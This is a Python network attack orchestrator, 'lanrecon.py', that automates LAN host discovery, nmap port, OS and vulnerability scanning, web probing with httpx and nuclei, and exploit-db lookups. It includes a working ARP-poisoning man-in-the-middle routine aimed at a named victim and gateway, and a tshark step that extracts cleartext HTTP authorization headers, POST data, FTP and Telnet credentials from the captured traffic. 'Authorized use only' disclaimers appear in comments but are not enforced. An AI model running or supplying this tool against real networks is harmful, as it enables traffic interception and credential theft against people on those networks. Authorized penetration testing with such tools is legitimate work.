#!/usr/bin/env python3
"""
lanrecon.py — orchestrator for authorized LAN reconnaissance & scanning.

ONLY run against networks / devices you own or are authorized to test.

Phases
------
1. Discovery       arp-scan + nmap -sn
2. Host scan       nmap -sS/-sT -sV -O [-p-] + curated NSE scripts
3. Passive sniff   tcpdump capture in parallel, tshark post-analysis
4. Web probe       httpx (+ nuclei if requested)
5. Exploit lookup  searchsploit (optional)
6. Report          report.md + summary.txt + per-host nmap files

Examples
--------
sudo python3 lanrecon.py --iface wlan1 --cidr 192.168.31.0/24 --mode fast
sudo python3 lanrecon.py --mode full --vuln --sniff --web --nuclei
"""
import argparse
import datetime as dt
import geo
import ipaddress
import json
import logging
import os
import re
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
import xml.etree.ElementTree as ET

LOG = logging.getLogger("lanrecon")
DRY = False

TOOLS = {
    "nmap": ["nmap"],
    "arp-scan": ["arp-scan"],
    "tcpdump": ["tcpdump"],
    "tshark": ["tshark"],
    "httpx": ["httpx", "httpx-toolkit"],
    "nuclei": ["nuclei"],
    "searchsploit": ["searchsploit"],
}


def preflight():
    """Report which external tools are available (linear, no side effects)."""
    res = {}
    for label, names in TOOLS.items():
        res[label] = have(*names)
    try:
        import scapy.all  # noqa: F401
        res["scapy"] = "ok"
    except Exception:  # noqa: BLE001
        res["scapy"] = None
    print(json.dumps(res, ensure_ascii=False, indent=2))
    return res


def load_my_objects(path):
    if not path or not os.path.exists(path):
        return {}
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
    except Exception:  # noqa: BLE001
        return {}
    out = {}
    for obj in data.get("hosts", []):
        if obj.get("ip"):
            out[obj["ip"]] = obj
    return out


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def have(*names):
    for n in names:
        if shutil.which(n):
            return n
    return None


def read(path):
    try:
        with open(path, "r", errors="ignore") as f:
            return f.read()
    except FileNotFoundError:
        return ""


def write(path, data):
    with open(path, "w", encoding="utf-8", errors="replace") as f:
        f.write(data)


def run(cmd, timeout=None):
    """Run a command, capture text output. Returns CompletedProcess or None."""
    LOG.debug("RUN %s", " ".join(cmd))
    if DRY:
        return None
    try:
        p = subprocess.run(
            cmd, capture_output=True, text=True,
            encoding="utf-8", errors="replace", timeout=timeout,
        )
    except FileNotFoundError:
        LOG.debug("tool not found: %s", cmd[0])
        return None
    except subprocess.TimeoutExpired:
        LOG.warning("timeout after %ss: %s", timeout, " ".join(cmd))
        return None
    if p.returncode != 0:
        LOG.debug("rc=%d %s :: %s", p.returncode, " ".join(cmd),
                  (p.stderr or "").strip()[:300])
    return p


def auto_iface():
    p = run(["ip", "route", "show", "default"], timeout=10)
    if p:
        m = re.search(r"default via \S+ dev (\S+)", p.stdout)
        if m:
            return m.group(1)
    return None


def auto_cidr(iface):
    p = run(["ip", "-4", "-o", "addr", "show", "dev", iface], timeout=10)
    if p:
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+/\d+)", p.stdout)
        if m:
            return m.group(1)
    return None


def own_ip(iface):
    p = run(["ip", "-4", "-o", "addr", "show", "dev", iface], timeout=10)
    if p:
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/", p.stdout)
        if m:
            return m.group(1)
    return None


def resolve_ip(host):
    """Pass through an IPv4 literal or resolve a hostname."""
    if not host:
        return None
    try:
        ipaddress.ip_address(host)
        return host
    except ValueError:
        pass
    try:
        return socket.gethostbyname(host)
    except OSError:
        return None


def _set_ip_forward(on):
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1" if on else "0")
    except OSError as exc:  # noqa: BLE001
        LOG.debug("ip_forward: %s", exc)


def _mac_from_neigh(ip):
    p = run(["ip", "neigh", "show", ip], timeout=5)
    if p:
        m = re.search(r"lladdr ([0-9a-fA-F:]{17})", p.stdout)
        if m:
            return m.group(1).lower()
    return None


def _arp_ping(scapy, iface, ip):
    try:
        ans, _ = scapy.srp(
            scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=ip),
            iface=iface, timeout=2, verbose=False,
        )
        for _, rcv in ans:
            return rcv.hwsrc
    except Exception as exc:  # noqa: BLE001
        LOG.debug("arp-ping %s: %s", ip, exc)
    return None


# --------------------------------------------------------------------------- #
# phase 1: discovery
# --------------------------------------------------------------------------- #
def discover(iface, cidr, outdir, backend="nmap"):
    ips, macs = set(), {}

    if backend == "netscan":
        try:
            import scanner
            data = scanner.discover(cidr)
            ips.update(data.get("hosts", []))
            for row in scanner.arp().get("arp", []):
                if row.get("ip"):
                    macs[row["ip"]] = (row.get("mac", ""), "")
        except Exception as exc:  # noqa: BLE001
            LOG.warning("netscan discovery failed: %s", exc)
        net = ipaddress.ip_network(cidr, strict=False)
        me = own_ip(iface)
        final = sorted(
            (ip for ip in ips
             if ip != me and ipaddress.ip_address(ip) in net),
            key=lambda x: ipaddress.ip_address(x),
        )
        LOG.info("live hosts: %d (netscan)", len(final))
        return final, macs

    if have("arp-scan"):
        p = run(["arp-scan", f"--interface={iface}", "--local"], timeout=180)
        if p:
            write(os.path.join(outdir, "arp.txt"), p.stdout)
            for line in p.stdout.splitlines():
                m = re.match(r"^(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:]{17})", line)
                if m:
                    ips.add(m.group(1))
                    macs[m.group(1)] = (m.group(2).lower(), "")

    ptxt = os.path.join(outdir, "ping.txt")
    p = run(["nmap", "-sn", cidr, "-oN", ptxt,
             "-oG", os.path.join(outdir, "ping.gnmap")], timeout=300)
    if p:
        text = read(ptxt)
        for block in re.split(r"\n\s*\n", text):
            ipm = re.search(
                r"Nmap scan report for (?:\S+ \()?(\d+\.\d+\.\d+\.\d+)\)?", block)
            if not ipm:
                continue
            ip = ipm.group(1)
            ips.add(ip)
            mm = re.search(r"MAC Address: ([0-9A-Fa-f:]{17}) \(([^)]*)\)", block)
            if mm:
                macs[ip] = (mm.group(1).lower(), mm.group(2))

    net = ipaddress.ip_network(cidr, strict=False)
    me = own_ip(iface)
    final = sorted(
        (ip for ip in ips
         if ip != me and ipaddress.ip_address(ip) in net),
        key=lambda x: ipaddress.ip_address(x),
    )
    LOG.info("live hosts: %d", len(final))
    return final, macs


# --------------------------------------------------------------------------- #
# phase 2: host scan
# --------------------------------------------------------------------------- #
def scan_host(ip, outdir, args):
    base = os.path.join(outdir, f"scan_{ip}")
    cmd = ["nmap", "-Pn", "-T4", "--open", "--version-all",
           "--host-timeout", f"{args.host_timeout}m"]
    cmd += ["-sS", "-O"] if os.geteuid() == 0 else ["-sT"]
    cmd += ["-p-"] if args.mode == "full" else ["--top-ports", "1000"]
    if args.udp:
        cmd += ["-sU", "--top-ports", "50"]
    if getattr(args, "min_rate", 0):
        cmd += ["--min-rate", str(args.min_rate)]
    if getattr(args, "max_retries", None) is not None:
        cmd += ["--max-retries", str(args.max_retries)]

    scripts = [
        "default", "banner", "http-title", "http-headers", "http-methods",
        "ssl-cert", "ssl-enum-ciphers",
        "smb-os-discovery", "smb-enum-shares", "smb-system-info",
        "snmp-info", "upnp-info", "rpcinfo",
    ]
    if args.vuln:
        scripts.append("vuln")
    cmd += ["--script", ",".join(scripts)]
    cmd += ["-oA", base, ip]

    LOG.info("  scanning %s ...", ip)
    run(cmd, timeout=args.host_timeout * 60 + 600)
    return base + ".xml"


def parse_scan(xml_path):
    res = {"ip": None, "hostname": "", "mac": "", "vendor": "",
           "os": [], "ports": [], "scripts": [], "label": "", "geo": None}
    if not os.path.exists(xml_path):
        return res
    try:
        root = ET.parse(xml_path).getroot()
    except ET.ParseError:
        LOG.debug("bad xml: %s", xml_path)
        return res
    for host in root.findall("host"):
        st = host.find("status")
        if st is not None and st.get("state") != "up":
            continue
        for addr in host.findall("address"):
            if addr.get("addrtype") == "ipv4":
                res["ip"] = addr.get("addr")
            elif addr.get("addrtype") == "mac":
                res["mac"] = (addr.get("addr") or "").lower()
                res["vendor"] = addr.get("vendor") or ""
        hn = host.find("hostnames")
        if hn is not None:
            names = [h.get("name") for h in hn.findall("hostname") if h.get("name")]
            res["hostname"] = ", ".join(names)
        for osm in host.findall("os/osmatch"):
            res["os"].append(f"{osm.get('name')} ({osm.get('accuracy')}%)")
        for port in host.findall("ports/port"):
            ste = port.find("state")
            state = ste.get("state") if ste is not None else "?"
            if state not in ("open", "open|filtered"):
                continue
            svc = port.find("service")
            res["ports"].append({
                "port": port.get("portid"),
                "proto": port.get("protocol"),
                "state": state,
                "name": svc.get("name", "") if svc is not None else "",
                "product": svc.get("product", "") if svc is not None else "",
                "version": svc.get("version", "") if svc is not None else "",
                "extrainfo": svc.get("extrainfo", "") if svc is not None else "",
            })
        for s in host.findall("hostscript/script"):
            res["scripts"].append({
                "id": s.get("id"),
                "output": (s.get("output") or "").strip(),
            })
    if not res["ip"]:
        return None
    return res


# --------------------------------------------------------------------------- #
# phase 3: passive sniff
# --------------------------------------------------------------------------- #
def analyze_pcap(pcap_path, outdir, fname="sniff_analysis.txt"):
    """Extract cleartext credentials/hosts from a capture with tshark."""
    if not os.path.exists(pcap_path) or not have("tshark"):
        return
    out = os.path.join(outdir, fname)
    lines = []
    checks = [
        ("HTTP Authorization", "http.authorization",
         ["ip.src", "http.host", "http.authorization"]),
        ("HTTP POST requests", 'http.request.method == "POST"',
         ["ip.src", "http.host", "http.request.uri"]),
        ("FTP commands", "ftp",
         ["ip.src", "ftp.request.command", "ftp.request.arg"]),
        ("Telnet (cleartext)", "telnet", ["ip.src", "telnet"]),
        ("DNS queries", "dns.qry.name", ["ip.src", "dns.qry.name"]),
    ]
    for title, filt, fields in checks:
        cmd = ["tshark", "-r", pcap_path, "-Y", filt, "-T", "fields"]
        for f in fields:
            cmd += ["-e", f]
        p = run(cmd, timeout=180)
        if p and p.stdout.strip():
            lines.append(f"== {title} ==")
            lines.append(p.stdout)
            lines.append("")
    if lines:
        write(out, "\n".join(lines))
        LOG.info("pcap analysis -> %s", out)


class Sniffer:
    def __init__(self, iface, outdir):
        self.iface = iface
        self.outdir = outdir
        self.pcap = os.path.join(outdir, "sniff.pcap")
        self.proc = None

    def start(self):
        if DRY:
            LOG.info("dry-run: sniff skipped")
            return
        if not have("tcpdump"):
            LOG.warning("tcpdump not found — sniff disabled")
            return
        LOG.info("sniffing on %s -> %s", self.iface, self.pcap)
        self.proc = subprocess.Popen(
            ["tcpdump", "-i", self.iface, "-w", self.pcap, "-s0", "-n", "-U"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )

    def stop(self):
        if not self.proc:
            return
        self.proc.send_signal(signal.SIGINT)
        try:
            self.proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            self.proc.kill()
        self.proc = None
        LOG.info("sniff stopped -> %s", self.pcap)

    def analyze(self):
        analyze_pcap(self.pcap, self.outdir)


# --------------------------------------------------------------------------- #
# phase 3b: ARP-poisoning MITM (authorized / own devices only)
# --------------------------------------------------------------------------- #
class Mitm:
    """Bidirectional ARP poisoning between victim and gateway + capture."""

    def __init__(self, iface, victim, gateway, outdir, interval=2.0):
        self.iface = iface
        self.victim = victim
        self.gateway = gateway
        self.outdir = outdir
        self.interval = interval
        self.pcap = os.path.join(outdir, "mitm.pcap")
        self.stop_event = threading.Event()
        self.proc = None
        self.threads = []
        self.ok = False
        self._scapy = None

    def start(self):
        if DRY:
            LOG.info("dry-run: mitm skipped")
            return False
        if os.geteuid() != 0:
            LOG.warning("mitm requires root — skipped")
            return False
        self.victim = resolve_ip(self.victim)
        self.gateway = resolve_ip(self.gateway)
        if not self.victim or not self.gateway:
            LOG.warning("mitm needs resolvable --victim and --gateway")
            return False
        try:
            import scapy.all as scapy
        except Exception as exc:  # noqa: BLE001
            LOG.warning("scapy not available (%s) — mitm skipped "
                        "(pip install scapy)", exc)
            return False
        try:
            my_mac = scapy.get_if_hwaddr(self.iface)
            vmac = (scapy.getmacbyip(self.victim)
                    or _mac_from_neigh(self.victim)
                    or _arp_ping(scapy, self.iface, self.victim))
            gmac = (scapy.getmacbyip(self.gateway)
                    or _mac_from_neigh(self.gateway)
                    or _arp_ping(scapy, self.iface, self.gateway))
        except Exception as exc:  # noqa: BLE001
            LOG.warning("mitm: MAC resolution failed: %s", exc)
            return False
        if not (my_mac and vmac and gmac):
            LOG.warning("mitm: unresolved MACs (self=%s victim=%s gw=%s)",
                        my_mac, vmac, gmac)
            return False

        self._scapy = scapy
        self._my_mac, self._vmac, self._gmac = my_mac, vmac, gmac
        LOG.info("MITM: %s <-> %s via %s", self.victim, self.gateway, self.iface)
        LOG.info("MITM: self_mac=%s victim_mac=%s gateway_mac=%s",
                 my_mac, vmac, gmac)

        _set_ip_forward(True)
        self.threads = [
            threading.Thread(target=self._poison,
                             args=(self.victim, self._vmac, self.gateway),
                             daemon=True),
            threading.Thread(target=self._poison,
                             args=(self.gateway, self._gmac, self.victim),
                             daemon=True),
        ]
        for t in self.threads:
            t.start()

        if have("tcpdump"):
            self.proc = subprocess.Popen(
                ["tcpdump", "-i", self.iface, "-w", self.pcap,
                 "-s0", "-n", "-U"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            LOG.info("MITM capture -> %s", self.pcap)

        self.ok = True
        return True

    def _poison(self, target_ip, target_mac, spoof_ip):
        pkt = (self._scapy.Ether(dst=target_mac, src=self._my_mac) /
               self._scapy.ARP(op=2, psrc=spoof_ip, pdst=target_ip,
                               hwsrc=self._my_mac, hwdst=target_mac))
        while not self.stop_event.is_set():
            try:
                self._scapy.sendp(pkt, iface=self.iface, verbose=False)
            except Exception as exc:  # noqa: BLE001
                LOG.debug("mitm sendp error: %s", exc)
                break
            self.stop_event.wait(self.interval)

    def stop(self):
        if not self.ok:
            return
        self.ok = False
        self.stop_event.set()
        for t in self.threads:
            t.join(timeout=3)

        LOG.info("MITM: restoring ARP tables ...")
        try:
            for tgt_ip, tgt_mac, real_ip, real_mac in (
                (self.victim, self._vmac, self.gateway, self._gmac),
                (self.gateway, self._gmac, self.victim, self._vmac),
            ):
                pkt = (self._scapy.Ether(dst=tgt_mac, src=real_mac) /
                       self._scapy.ARP(op=2, psrc=real_ip, pdst=tgt_ip,
                                       hwsrc=real_mac, hwdst=tgt_mac))
                for _ in range(5):
                    self._scapy.sendp(pkt, iface=self.iface, verbose=False)
                    time.sleep(0.2)
        except Exception as exc:  # noqa: BLE001
            LOG.debug("mitm restore error: %s", exc)

        if self.proc:
            self.proc.send_signal(signal.SIGINT)
            try:
                self.proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                self.proc.kill()
            self.proc = None

        _set_ip_forward(False)
        LOG.info("MITM stopped, ARP restored")


# --------------------------------------------------------------------------- #
# phase 4: web probe
# --------------------------------------------------------------------------- #
WEB_PORTS = {"80", "443", "3000", "3001", "8008", "8080", "8081",
             "8443", "8380", "8381", "8382", "8383", "8384", "8899", "8999"}


def phase_web(hosts, outdir, run_nuclei):
    httpx = have("httpx", "httpx-toolkit")
    if not httpx:
        LOG.warning("httpx not found — web probe skipped")
        return
    urls = []
    for h in hosts:
        for p in h["ports"]:
            if p["proto"] != "tcp":
                continue
            if p["port"] in WEB_PORTS or p["name"] in ("http", "https", "http-proxy"):
                scheme = "https" if p["port"] in ("443", "8443") or "https" in p["name"] else "http"
                urls.append(f"{scheme}://{h['ip']}:{p['port']}")
    if not urls:
        return
    urls_file = os.path.join(outdir, "urls.txt")
    write(urls_file, "\n".join(urls))
    live = os.path.join(outdir, "httpx.txt")
    LOG.info("web probe (%d urls)", len(urls))
    run([httpx, "-l", urls_file, "-silent", "-title", "-tech-detect",
         "-status-code", "-o", live], timeout=600)
    if run_nuclei and have("nuclei"):
        LOG.info("nuclei scan (web)")
        nuc = os.path.join(outdir, "nuclei.txt")
        run(["nuclei", "-l", live, "-severity", "low,medium,high,critical",
             "-stats", "-o", nuc], timeout=3600)


# --------------------------------------------------------------------------- #
# phase 5: exploit lookup
# --------------------------------------------------------------------------- #
def phase_searchsploit(hosts, outdir):
    if not have("searchsploit"):
        return
    lines, seen = [], set()
    for h in hosts:
        for p in h["ports"]:
            prod = p["product"].strip()
            if not prod:
                continue
            q = f"{prod} {p['version']}".strip()
            if q in seen:
                continue
            seen.add(q)
            r = run(["searchsploit", "--json", prod, p["version"]], timeout=30)
            if r and r.returncode == 0 and "RESULTS_EXPLOIT" in (r.stdout or ""):
                lines.append(f"## {h['ip']} {p['port']}/{p['proto']}  {q}")
                lines.append((r.stdout or "")[:5000])
                lines.append("")
    if lines:
        path = os.path.join(outdir, "searchsploit.txt")
        write(path, "\n".join(lines))
        LOG.info("exploit lookup -> %s", path)


# --------------------------------------------------------------------------- #
# phase 6: report
# --------------------------------------------------------------------------- #
def write_report(hosts, macs, outdir, started):
    summary = []
    report = [
        "# LAN Recon Report",
        f"",
        f"- date: {started}",
        f"- hosts: {len(hosts)}",
        "",
    ]
    for h in hosts:
        ip = h["ip"]
        mac, vendor = macs.get(ip, (h["mac"], h["vendor"]))
        title = f"## {ip}"
        if h["hostname"]:
            title += f"  ({h['hostname']})"
        report.append(title)
        if mac:
            report.append(f"- MAC: `{mac}`  {vendor}")
        if h["os"]:
            report.append(f"- OS: {', '.join(h['os'])}")
        if h.get("label"):
            report.append(f"- моё устройство: {h['label']}")
        g = h.get("geo") or {}
        if g.get("country"):
            report.append(f"- geo: {g.get('country')} {g.get('city', '')} "
                          f"ASN {g.get('asn', '')}")
        if h["ports"]:
            report.append("- open ports:")
            for p in h["ports"]:
                svc = " ".join(x for x in (p["name"], p["product"], p["version"]) if x)
                report.append(f"  - `{p['port']}/{p['proto']}` {svc}")
                summary.append(f"{ip}  {p['port']}/{p['proto']}  {svc}")
        else:
            report.append("- open ports: none")
        if h["scripts"]:
            report.append("- NSE highlights:")
            for s in h["scripts"]:
                out = s["output"].splitlines()
                if out:
                    report.append(f"  - `{s['id']}`: {out[0][:160]}")
        report.append("")

    write(os.path.join(outdir, "report.md"), "\n".join(report))
    write(os.path.join(outdir, "summary.txt"), "\n".join(summary))

    data = {"started": started, "hosts": []}
    for h in hosts:
        mac, vendor = macs.get(h["ip"], (h["mac"], h["vendor"]))
        data["hosts"].append({
            "ip": h["ip"],
            "hostname": h["hostname"],
            "mac": mac,
            "vendor": vendor,
            "os": h["os"],
            "ports": h["ports"],
            "scripts": h["scripts"],
            "label": h.get("label", ""),
            "geo": h.get("geo"),
        })
    write(os.path.join(outdir, "results.json"),
          json.dumps(data, ensure_ascii=False, indent=2))
    LOG.info("report -> %s/report.md", outdir)

    print("\n===== SUMMARY =====")
    for line in summary:
        print(line)


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
def setup_logging(debug, outdir):
    LOG.setLevel(logging.DEBUG)
    fmt = logging.Formatter("[%(asctime)s] %(levelname)-7s %(message)s",
                            "%H:%M:%S")
    sh = logging.StreamHandler(sys.stdout)
    sh.setLevel(logging.DEBUG if debug else logging.INFO)
    sh.setFormatter(fmt)
    LOG.addHandler(sh)
    fh = logging.FileHandler(os.path.join(outdir, "run.log"), encoding="utf-8")
    fh.setLevel(logging.DEBUG)
    fh.setFormatter(fmt)
    LOG.addHandler(fh)


def main():
    global DRY
    ap = argparse.ArgumentParser(
        description="Authorized LAN reconnaissance orchestrator "
                    "(own devices only).")
    ap.add_argument("--iface", help="interface (default: default route iface)")
    ap.add_argument("--cidr", help="subnet CIDR (default: iface subnet)")
    ap.add_argument("--mode", choices=["fast", "full"], default="fast")
    ap.add_argument("--out", help="output dir")
    ap.add_argument("--debug", action="store_true", help="verbose debug log")
    ap.add_argument("--dry-run", action="store_true", help="print commands, do nothing")
    ap.add_argument("--sniff", action="store_true", help="passive tcpdump + tshark")
    ap.add_argument("--vuln", action="store_true", help="add nmap vuln scripts")
    ap.add_argument("--udp", action="store_true", help="also scan top UDP ports")
    ap.add_argument("--web", action="store_true", help="httpx web probe")
    ap.add_argument("--nuclei", action="store_true", help="nuclei vulnerability scan")
    ap.add_argument("--searchsploit", action="store_true", help="exploit-db lookup")
    ap.add_argument("--host-timeout", type=int, default=10, help="minutes per host")
    ap.add_argument("--exclude", default="", help="comma list of IPs to skip")
    ap.add_argument("--mitm", action="store_true",
                    help="ARP-poison MITM (needs root + scapy)")
    ap.add_argument("--victim", help="MITM victim IP or domain")
    ap.add_argument("--gateway", help="MITM gateway IP or domain")
    ap.add_argument("--mitm-duration", type=int, default=0,
                    help="auto-stop MITM after N seconds (0 = until scan ends)")
    ap.add_argument("--mitm-interval", type=float, default=2.0,
                    help="ARP poison packet interval (seconds)")
    ap.add_argument("--check", action="store_true",
                    help="only check external tools and exit")
    ap.add_argument("--geo", action="store_true",
                    help="geo/ASN enrich public IPs (mmdb or ip-api)")
    ap.add_argument("--mmdb", help="GeoLite2 .mmdb (needs python maxminddb)")
    ap.add_argument("--my-objects",
                    help="JSON of own devices: {hosts:[{ip,label}]}")
    ap.add_argument("--min-rate", type=int, default=0, help="nmap --min-rate")
    ap.add_argument("--max-retries", type=int, default=2,
                    help="nmap --max-retries")
    ap.add_argument("--scanner", choices=["nmap", "netscan"], default="nmap",
                    help="discovery backend (netscan = native rust/py)")
    args = ap.parse_args()

    if args.check:
        preflight()
        return

    DRY = args.dry_run
    started = dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    iface = args.iface or auto_iface()
    if not iface:
        sys.exit("cannot detect interface; use --iface")
    cidr = args.cidr or auto_cidr(iface)
    if not cidr:
        sys.exit("cannot detect subnet; use --cidr")

    outdir = args.out or f"recon_{dt.datetime.now():%Y%m%d_%H%M%S}"
    os.makedirs(outdir, exist_ok=True)
    setup_logging(args.debug, outdir)
    my_objects = load_my_objects(args.my_objects)

    if os.geteuid() != 0:
        LOG.warning("not root: using -sT and no OS detection")

    LOG.info("iface=%s cidr=%s mode=%s out=%s", iface, cidr, args.mode, outdir)

    sniffer = Sniffer(iface, outdir) if args.sniff else None
    if sniffer:
        sniffer.start()

    mitm = None
    if args.mitm:
        mitm = Mitm(iface, args.victim, args.gateway, outdir,
                    interval=args.mitm_interval)
        if mitm.start() and args.mitm_duration > 0:
            timer = threading.Timer(args.mitm_duration, mitm.stop)
            timer.daemon = True
            timer.start()
            LOG.info("MITM will auto-stop in %ss", args.mitm_duration)

    try:
        ips, macs = discover(iface, cidr, outdir, args.scanner)
        excluded = {x.strip() for x in args.exclude.split(",") if x.strip()}
        ips = [ip for ip in ips if ip not in excluded]

        hosts = []
        for ip in ips:
            xml = scan_host(ip, outdir, args)
            h = parse_scan(xml)
            if not h:
                LOG.warning("no result for %s (scan incomplete)", ip)
                continue
            obj = my_objects.get(ip) or {}
            if obj.get("label"):
                h["label"] = obj["label"]
            if args.geo:
                h["geo"] = geo.lookup(ip, args.mmdb)
            else:
                h["geo"] = {"ip": ip, "private": geo.is_private(ip),
                            "source": "private"}
            hosts.append(h)

        if args.web:
            phase_web(hosts, outdir, args.nuclei)
        if args.searchsploit:
            phase_searchsploit(hosts, outdir)

        write_report(hosts, macs, outdir, started)
    finally:
        if mitm:
            try:
                mitm.stop()
                if mitm.pcap and os.path.exists(mitm.pcap):
                    analyze_pcap(mitm.pcap, outdir, "mitm_analysis.txt")
            except Exception as exc:  # noqa: BLE001
                LOG.debug("mitm cleanup failed: %s", exc)
        if sniffer:
            sniffer.stop()
            try:
                sniffer.analyze()
            except Exception as exc:  # noqa: BLE001
                LOG.debug("sniff analysis failed: %s", exc)


def _on_sigterm(signum, frame):  # noqa: ARG001
    raise KeyboardInterrupt


if __name__ == "__main__":
    signal.signal(signal.SIGTERM, _on_sigterm)
    try:
        main()
    except KeyboardInterrupt:
        LOG.warning("interrupted by user")
        sys.exit(130)
